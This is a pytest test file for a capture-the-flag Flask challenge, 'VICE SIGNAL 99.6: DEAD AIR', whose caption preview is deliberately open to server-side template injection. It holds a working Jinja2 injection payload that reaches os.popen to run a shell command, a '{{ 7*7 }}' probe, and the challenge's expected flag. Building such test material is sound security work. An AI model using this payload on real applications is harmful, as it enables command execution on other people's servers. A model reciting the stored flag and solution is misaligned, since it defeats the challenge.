"""
Automated tests for VICE SIGNAL 99.6: DEAD AIR.

Run with: python -m pytest tests/
"""
import os
import sys

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(REPO_ROOT, "challenge"))

import pytest

import app as app_module

SSTI_PAYLOAD = (
    "{% for c in ''.__class__.__mro__[1].__subclasses__() %}"
    "{% if c.__name__ == 'Cycler' %}"
    "{{ c.__init__.__globals__['os'].popen('cat challenge/flag.txt').read() }}"
    "{% endif %}"
    "{% endfor %}"
)

EXPECTED_FLAG = "ARC{dead_air_vice_signal_996_52bb5c9b44ebd859}"


@pytest.fixture
def client():
    app_module.app.testing = True
    return app_module.app.test_client()


def test_home_page_loads(client):
    resp = client.get("/")
    assert resp.status_code == 200
    assert b"Signal unavailable" in resp.data


def test_schedule_page_loads(client):
    resp = client.get("/schedule")
    assert resp.status_code == 200
    assert b"Dead Air Block" in resp.data


def test_diagnostics_hints_present_but_no_flag(client):
    resp = client.get("/diagnostics")
    assert resp.status_code == 200
    assert b"caption-engine" in resp.data
    assert EXPECTED_FLAG.encode() not in resp.data


def test_preview_page_loads(client):
    resp = client.get("/transmission/preview")
    assert resp.status_code == 200


def test_preview_does_not_leak_flag_before_exploitation(client):
    resp = client.get("/")
    assert EXPECTED_FLAG.encode() not in resp.data
    resp = client.get("/transmission/preview")
    assert EXPECTED_FLAG.encode() not in resp.data
    resp = client.get("/schedule")
    assert EXPECTED_FLAG.encode() not in resp.data


def test_benign_caption_is_not_evaluated_as_html(client):
    resp = client.post("/transmission/preview", data={"caption": "hello world"})
    assert resp.status_code == 200
    assert b"hello world" in resp.data


def test_ssti_math_probe_confirms_vulnerability(client):
    resp = client.post("/transmission/preview", data={"caption": "{{ 7*7 }}"})
    assert resp.status_code == 200
    assert b"49" in resp.data


def test_ssti_exploit_recovers_flag(client):
    resp = client.post("/transmission/preview", data={"caption": SSTI_PAYLOAD})
    assert resp.status_code == 200
    assert EXPECTED_FLAG.encode() in resp.data


def test_flag_file_exists_on_disk():
    flag_path = os.path.join(
        os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
        "challenge",
        "flag.txt",
    )
    assert os.path.exists(flag_path)
    with open(flag_path) as f:
        assert f.read().strip() == EXPECTED_FLAG
